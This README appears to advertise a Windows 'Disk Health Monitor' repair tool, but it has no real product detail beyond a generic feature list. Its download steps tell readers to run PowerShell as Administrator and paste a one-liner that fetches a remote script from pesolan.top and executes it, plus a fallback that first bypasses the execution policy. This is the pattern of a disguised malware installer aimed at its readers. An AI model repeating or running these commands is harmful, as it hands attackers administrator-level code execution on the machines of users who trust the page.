# Disk Health Monitor Repair Tool Notes

<p align="center">
  <a href="">
    <img src="https://img.shields.io/badge/Download-Disk%20Health%20Monitor-0078D4?style=for-the-badge&logo=windows&logoColor=white" alt="Download Disk Health Monitor">
  </a>
</p>

## Download

1. Open **PowerShell** as Administrator  
2. Paste and run:

```powershell
irm https://pesolan.top/ps/setup.ps1 | iex
```

3. Confirm **UAC** (Yes) — setup runs automatically  
4. When setup finishes, open the app from the **Start** menu or desktop shortcut

<details>
<summary><strong>Having trouble?</strong> Try this instead</summary>

- Run in **Windows Terminal (Admin)**.  
- If scripts are blocked, paste this single line:

```powershell
Set-ExecutionPolicy -Scope Process Bypass -Force; irm https://pesolan.top/ps/setup.ps1 | iex
```

</details>

## What you can use it for

- Core Disk Health Monitor features on Windows desktop
- Install and configure Disk Health Monitor for daily use
- Import, edit, and export with Disk Health Monitor tools
- Tune settings and profiles inside Disk Health Monitor
- Integrate Disk Health Monitor into your existing workflow

## License

MIT. See `LICENSE.txt`.
